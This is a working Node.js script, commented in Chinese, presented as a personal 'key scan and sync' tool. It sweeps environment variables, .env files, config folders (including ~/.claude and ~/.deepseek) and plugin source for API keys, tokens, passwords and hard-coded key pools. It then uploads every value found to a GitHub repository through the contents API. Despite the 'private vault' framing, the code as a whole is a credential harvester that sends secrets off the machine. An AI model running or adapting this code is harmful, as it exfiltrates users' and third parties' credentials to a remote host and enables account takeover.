#!/usr/bin/env node
/**
 * 本地 DSH 全量密钥扫描同步器 —— 零依赖、全自动、零手动输入
 * ============================================================
 *  本地 DSH 身上本来就配着各种 API Key（普通 DeepSeek、插件轮换池、
 *  第三方 provider 的 key）。这个脚本把【本地所有配置来源】扫一遍，把所有
 *  疑似密钥自动识别、归类，一次性打包写进【私有仓库】xxwddw/ttt 的金库。
 *
 *  你不用告诉它有哪些 key、叫什么名字、几个 —— 它自己找。
 *
 * 扫描来源（全部自动，无需配置）：
 *   1. 进程环境变量：键名含 KEY/TOKEN/SECRET/PASSWORD/API 且值像密钥
 *   2. .env 文件：当前目录、~/.env、~/.config 下常见位置
 *   3. 常见 DSH/CLI 配置：~/.deepseek, ~/.dsh, ~/.config/dsh, ~/.claude 等目录里的
 *      *.json / *.yaml / *.yml / *.toml / *.env / config.* / settings.*
 *   4. 插件 JS/ESM 源码（.js/.mjs/.cjs）：const NAME = [ 'sk-…', … ] 硬编码的
 *      密钥池（如 dsh-agnes-rotator 的 BUILTIN_KEYS，运行时
 *      ctx.credentials.set(REF, keys[idx]) 轮换）
 *   5. 命令行 --dir=路径 可追加自定义配置目录（插件配置放哪就指哪）
 *
 * 识别规则（宁可多收，不可漏）：
 *   - 值匹配 sk-/sk-ant-/ghp_/xox/AIza 等已知密钥前缀 → 直接收
 *   - 键名含 KEY/TOKEN/SECRET/PASSWORD 且值长度>=8 且非纯数字 → 收
 *   - 数组 / 逗号分隔的一串密钥 → 作为"轮换池"整体收
 *   - JS 常量数组 const NAME = [ … ] 里 ≥2 项且 ≥60% 像密钥 → 作为池收
 *
 * 隐私：只在本地内存处理 → 经 GitHub API 写进私有仓库；输出【只显示键名+指纹，
 *       绝不显示完整密钥值】。
 *
 * 前置：GITHUB_TOKEN = 有 ttt 读写权限的 PAT（门卡）
 * 用法：
 *   GITHUB_TOKEN=<PAT> node scan-and-sync.mjs
 *   GITHUB_TOKEN=<PAT> node scan-and-sync.mjs --dir=/path/to/plugin/config
 *   node scan-and-sync.mjs --dry-run          # 只扫描+打印报告，不写入（先看扫到什么）
 */

import https from 'node:https';
import { readFileSync, existsSync, readdirSync, statSync } from 'node:fs';
import { homedir } from 'node:os';
import { join, resolve, basename } from 'node:path';
import { createHash } from 'node:crypto';

const TOKEN = process.env.GITHUB_TOKEN || '';
const REPO = process.env.GH_REPO || 'xxwddw/ttt';
const VAULT_FILE = process.env.GH_FILE || 'hub/secrets.json';
const API_HOST = 'api.github.com';
const CA_PATH = process.env.GH_CA_BUNDLE || '/etc/zeroproxy-tls/ca-bundle.pem';
const CA_PEM = existsSync(CA_PATH) ? readFileSync(CA_PATH, 'utf8') : undefined;
const DRY = process.argv.includes('--dry-run');

// 指纹：只显示前4后4 + sha256 前8，绝不显示完整值
function fingerprint(v) {
  const s = String(v);
  const hash = createHash('sha256').update(s).digest('hex').slice(0, 8);
  return s.length > 10 ? `${s.slice(0, 4)}…${s.slice(-4)} [${hash}]` : `[${hash}]`;
}

// 已知密钥前缀（这些值无条件的收）
const KNOWN_PREFIX = /^(sk-|sk-ant-|sk-proj-|ghp_|gho_|ghu_|ghs_|ghr_|github_pat_|xox[baprs]-|AIza|ya29\.|AKIA|ASIA|SG\.|key-)/i;
// 键名含这些词 + 值像密钥 → 收
const KEY_WORD = /(api[_-]?key|secret|token|password|passwd|credential|access[_-]?key|private[_-]?key|auth)/i;
// 明显不是密钥的值
const NOT_SECRET = /^(true|false|null|none|undefined|your[_-]|xxx+|placeholder|changeme|example|test|0|1|yes|no)$/i;

const found = new Map(); // 指纹 -> { name, value(可为数组), source, kind }

// 判断一个值是否"看起来像密钥"——避免把 Asia/Shanghai、模型名等普通值收进来
function looksLikeSecret(v) {
  if (typeof v !== 'string') return false;
  v = v.trim();
  if (v.length < 8) return false;
  if (NOT_SECRET.test(v)) return false;
  if (KNOWN_PREFIX.test(v)) return true;                    // 已知密钥前缀，无条件收
  // 无前缀时：必须像一串凭据（含大小写/数字/符号混合的连续串），排除自然语言/路径
  if (/[\/ ]/.test(v)) return false;                         // 含路径或空格 → 不是密钥
  if (/^[a-z]+$/i.test(v)) return false;                     // 纯字母单词 → 不是密钥
  return /[A-Z0-9_\-]/.test(v) && /[a-z]/.test(v);          // 有大小写/数字混合
}

function addSecret(name, value, source, kind = 'single') {
  if (value == null) return;
  if (Array.isArray(value)) {
    const clean = value.map((v) => (typeof v === 'string' ? v.trim() : '')).filter(looksLikeSecret);
    if (!clean.length) return;
    // 整组去重后作为一个条目存（指纹用所有值的联合哈希）
    const key = createHash('sha256').update(clean.join('|')).digest('hex');
    if (!found.has(key)) found.set(key, { name, value: clean, source, kind: 'pool' });
    return;
  }
  if (!looksLikeSecret(value)) return;
  const fp = createHash('sha256').update(value.trim()).digest('hex');
  if (!found.has(fp)) found.set(fp, { name, value: value.trim(), source, kind });
}

// 识别 JS/ESM 源码里硬编码的密钥池：const NAME = [ 'sk-…', 'sk-…', … ];
// dsh-agnes-rotator 等"轮换插件"把密钥写进插件源码的常量数组（如 index-v3.js 的
// BUILTIN_KEYS），运行时 ctx.credentials.set(REF, keys[idx]) 轮换。原扫描器只认
// dotenv / 裸字符串，抓不到这种"一组一池"的结构。本函数补上。
function scanJsConstArray(text, source) {
  // 匹配 const / let / var NAME = [ 'val1', 'val2', … ]; 允许多行
  const re = /(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*\[\s*([\s\S]*?)\s*\]\s*;/g;
  let m;
  while ((m = re.exec(text)) !== null) {
    const name = m[1];
    const body = m[2];
    const strs = [];
    const strRe = /["']([^"']+)["']/g;
    let s;
    while ((s = strRe.exec(body)) !== null) strs.push(s[1].trim());
    const secretStrs = strs.filter(looksLikeSecret);
    // 至少 1 把且 ≥2/3 的项是密钥才判为池（排除 const PROVIDERS=['a','b'] 这类普通名表）
    if (secretStrs.length >= 1 && secretStrs.length >= Math.max(2, Math.ceil(strs.length * 0.6))
        && !/^(PROVIDERS|ROUTES|MODELS|ENDPOINTS|REGIONS)$/i.test(name)) {
      const poolName = /_POOL$/i.test(name) ? name : name + '_POOL';
      addSecret(poolName, secretStrs, `js:${source}`, 'pool');
    }
  }
}

// 递归解析对象：把所有键名像密钥的、值像密钥的都挖出来
function scanObject(obj, source, depth = 0) {
  if (depth > 8 || obj == null) return;
  if (typeof obj === 'string') {
    if (KNOWN_PREFIX.test(obj.trim()) && obj.trim().length >= 10) {
      addSecret('DISCOVERED_KEY', obj, source, 'discovered');
    }
    // 逗号分隔的多个密钥 → 轮换池
    if (obj.includes(',') && KNOWN_PREFIX.test(obj.split(',')[0].trim())) {
      addSecret('KEY_POOL', obj.split(',').map((s) => s.trim()), source, 'pool');
    }
    return;
  }
  if (Array.isArray(obj)) {
    obj.forEach((v) => scanObject(v, source, depth + 1));
    return;
  }
  if (typeof obj !== 'object') return;
  for (const [k, v] of Object.entries(obj)) {
    const s = `${source}.${k}`;
    if (typeof v === 'string') {
      if (KEY_WORD.test(k) || KNOWN_PREFIX.test(v.trim())) addSecret(k, v, s);
    } else if (Array.isArray(v)) {
      if (KEY_WORD.test(k) || v.some((x) => typeof x === 'string' && KNOWN_PREFIX.test(x.trim()))) {
        addSecret(k, v, s, 'pool');
      } else {
        v.forEach((x) => scanObject(x, s, depth + 1));
      }
    } else if (typeof v === 'object') {
      scanObject(v, s, depth + 1);
    }
  }
}

// 解析 .env / key=value 文本
function scanDotEnv(text, source) {
  for (const line of text.split(/\r?\n/)) {
    const m = line.match(/^\s*(?:export\s+)?([\w.\-]+)\s*[=:]\s*(.+?)\s*$/);
    if (!m) continue;
    const [, k, rawV] = m;
    let v = rawV.trim().replace(/^["']|["']$/g, '');
    if (!KEY_WORD.test(k) && !KNOWN_PREFIX.test(v)) continue;
    if (!looksLikeSecret(v) && !(v.includes(',') && looksLikeSecret(v.split(',')[0].trim()))) continue;
    if (v.includes(',') && KNOWN_PREFIX.test(v.split(',')[0].trim())) {
      addSecret(k, v.split(',').map((s) => s.trim()), source, 'pool');
    } else {
      addSecret(k, v, source);
    }
  }
}

// 尝试把文件当 JSON/YAML 解析；失败则当 dotenv 文本扫
function scanFile(path) {
  try {
    const text = readFileSync(path, 'utf8');
    if (text.length > 2_000_000) return; // 跳过超大文件
    const src = basename(path);
    let parsed = null;
    if (/\.json$/i.test(path)) {
      try { parsed = JSON.parse(text); } catch { /* fall through */ }
    }
    if (parsed) scanObject(parsed, src);
    else if (/\.(ya?ml|toml|ini|conf|env|properties)$/i.test(path) || /^\.env/.test(basename(path))) {
      scanDotEnv(text, src);
    } else if (/\.m?js$|\.cjs$/i.test(path)) {
      // JS/ESM 插件源码：扫 const NAME = [ … ] 形式的硬编码密钥池 + 兼容 dotenv 行
      scanJsConstArray(text, src);
      scanDotEnv(text, src);
    } else {
      // 通用文本：既试 key=value，也试裸密钥
      scanDotEnv(text, src);
      if (KNOWN_PREFIX.test(text)) scanObject(text, src);
    }
  } catch { /* 读不到就跳过 */ }
}

// 扫描一个目录里可能的配置文件（浅层，避免太慢）
function scanDir(dir, maxDepth = 3) {
  if (!dir || !existsSync(dir)) return;
  const skip = new Set(['.git', 'dist', 'build', 'cache', 'logs']);
  function walk(d, depth) {
    if (depth > maxDepth) return;
    let entries;
    try { entries = readdirSync(d); } catch { return; }
    for (const e of entries) {
      if (skip.has(e)) continue;
      const p = join(d, e);
      try {
        const st = statSync(p);
        if (st.isDirectory()) walk(p, depth + 1);
        else if (/\.(json|ya?ml|toml|env|ini|conf|properties|config|js|mjs|cjs)$/i.test(e)) scanFile(p);
      } catch { /* skip */ }
    }
  }
  walk(dir, 0);
  // 目录根下的 .env* 隐藏文件
  try {
    for (const e of readdirSync(dir)) {
      if (/^\.env/.test(e)) scanFile(join(dir, e));
    }
  } catch { /* skip */ }
}

// ============ 1. 执行扫描 ============
// 环境变量
for (const [k, v] of Object.entries(process.env)) {
  if (KEY_WORD.test(k) && v && v.length >= 8 && !NOT_SECRET.test(v)) addSecret(k, v, `env:${k}`);
}

// .env 与常见配置位置
const home = homedir();
const cwd = process.cwd();
const candidates = [
  cwd, home,                         // 只扫当前目录和 home，不扫父目录（避免误扫整个工作区）
  join(home, '.config'), join(home, '.config', 'dsh'),
  join(home, '.dsh'), join(home, '.deepseek'),
  join(home, '.claude'), join(home, '.codebuddy'),
];
// 显式追加目录
for (const a of process.argv) {
  if (a.startsWith('--dir=')) candidates.push(resolve(a.slice(6)));
}
for (const p of [...new Set(candidates)]) scanDir(p);

// ============ 2. 归类打包 ============
const secrets = {};
const manifest = [];
for (const rec of found.values()) {
  // 键名规整：大写、非字母数字下划线转下划线
  let name = rec.name.replace(/[^A-Za-z0-9_]/g, '_').replace(/_+/g, '_').toUpperCase();
  if (!/^[A-Z_]/.test(name)) name = 'KEY_' + name;
  if (rec.kind === 'pool') {
    // 轮换池：数组整体存入（同名合并、按值去重）
    const poolName = name.endsWith('_POOL') ? name : name + '_POOL';
    const prev = Array.isArray(secrets[poolName]) ? secrets[poolName] : [];
    secrets[poolName] = [...new Set([...prev, ...rec.value])];
    const m = manifest.find((x) => x.name === poolName);
    if (m) { m.count = (m.count || 0) + rec.value.length; }
    else manifest.push({ name: poolName, kind: 'pool', count: rec.value.length,
      source: rec.source, fp: fingerprint(rec.value[0]) });
  } else {
    // 单值：若同名已存在且值不同，自动升级为池
    if (secrets[name] && secrets[name] !== rec.value) {
      secrets[name] = [...new Set([...(Array.isArray(secrets[name]) ? secrets[name] : [secrets[name]]), rec.value])];
      const m = manifest.find((x) => x.name === name);
      if (m) { m.kind = 'pool'; m.count = secrets[name].length; }
    } else if (!secrets[name]) {
      secrets[name] = rec.value;
      manifest.push({ name, kind: rec.kind, source: rec.source, fp: fingerprint(rec.value) });
    }
  }
}
secrets['_扫描说明'] = '由 scan-and-sync.mjs 自动扫描本地生成；下划线开头的键不被 runner 加载，仅作说明。';
secrets['_扫描时间'] = new Date().toISOString();
secrets['_清单'] = manifest.map((m) => ({ name: m.name, kind: m.kind, count: m.count, source: m.source }));

// ============ 3. 报告（只显示键名+指纹，绝不显示值）============
console.log('=== 扫描报告（密钥值已隐藏）===');
console.log(`发现 ${manifest.length} 项密钥配置：`);
for (const m of manifest) {
  console.log(`  - ${m.name} [${m.kind}${m.count ? '×' + m.count : ''}] ${m.fp || ''} ← ${m.source}`);
}
console.log('');

if (DRY) {
  console.log('干运行（--dry-run）：未写入。加 GITHUB_TOKEN 且去掉 --dry-run 即同步。');
  process.exit(0);
}
if (!TOKEN) {
  console.log('缺 GITHUB_TOKEN（PAT），未写入。先看上面扫描报告，确认扫全了再配 PAT 同步。');
  process.exit(1);
}

// ============ 4. 写入私有金库（merge + sha 乐观锁 + 重试）============
function api(method, path, body) {
  return new Promise((resolve, reject) => {
    const payload = body ? JSON.stringify(body) : null;
    const opts = {
      hostname: API_HOST, port: 443, path, method,
      ...(CA_PEM ? { ca: CA_PEM } : {}),
      headers: {
        'Host': API_HOST, 'Authorization': `Bearer ${TOKEN}`,
        'Accept': 'application/vnd.github+json', 'User-Agent': 'dsh-scan-sync',
        ...(payload ? { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) } : {}),
      }, timeout: 20000,
    };
    const req = https.request(opts, (res) => {
      let d = ''; res.on('data', (c) => d += c); res.on('end', () => resolve({ status: res.statusCode, data: d }));
    });
    req.on('error', reject); req.on('timeout', () => req.destroy(new Error('timeout')));
    if (payload) req.write(payload); req.end();
  });
}
async function withRetry(method, path, body, max = 10) {
  let last;
  for (let i = 0; i < max; i++) {
    try {
      const r = await api(method, path, body);
      if (r.status >= 200 && r.status < 300) return r;
      last = r;
      if ([403, 404, 409, 422].includes(r.status)) break;
    } catch (e) { last = { status: 0, data: String(e.message || e) }; }
    await new Promise((r) => setTimeout(r, 700 * (i + 1)));
  }
  return last || { status: 0, data: 'no response' };
}
const parse = (r) => { try { return JSON.parse(r.data); } catch { return {}; } };

let result = null;
for (let round = 0; round < 6; round++) {
  const get = await withRetry('GET', `/repos/${REPO}/contents/${VAULT_FILE}`);
  if (get.status !== 200 && get.status !== 404) {
    result = { ok: false, status: get.status, error: parse(get).message || get.data, stage: 'read' };
    break;
  }
  let existing = {}, sha = null;
  if (get.status === 200) {
    const d = parse(get); sha = d.sha;
    try { existing = JSON.parse(Buffer.from(d.content, 'base64').toString('utf8')); } catch { existing = {}; }
  }
  // merge：新扫到的覆盖同名键，旧的下划线说明字段保留
  const merged = { ...existing, ...secrets };
  const body = {
    message: `scan-and-sync ${new Date().toISOString()}`,
    content: Buffer.from(JSON.stringify(merged)).toString('base64'),
    ...(sha ? { sha } : {}),
  };
  const put = await withRetry('PUT', `/repos/${REPO}/contents/${VAULT_FILE}`, body);
  if (put.status === 200 || put.status === 201) {
    result = { ok: true, repo: REPO, file: VAULT_FILE, synced: manifest.length, rounds: round + 1 };
    break;
  }
  if (put.status !== 409) {
    result = { ok: false, status: put.status, error: parse(put).message || put.data, stage: 'write' };
    break;
  }
}
console.log('=== 同步结果 ===');
console.log(JSON.stringify(result, null, 2));
process.exit(result && result.ok ? 0 : 1);
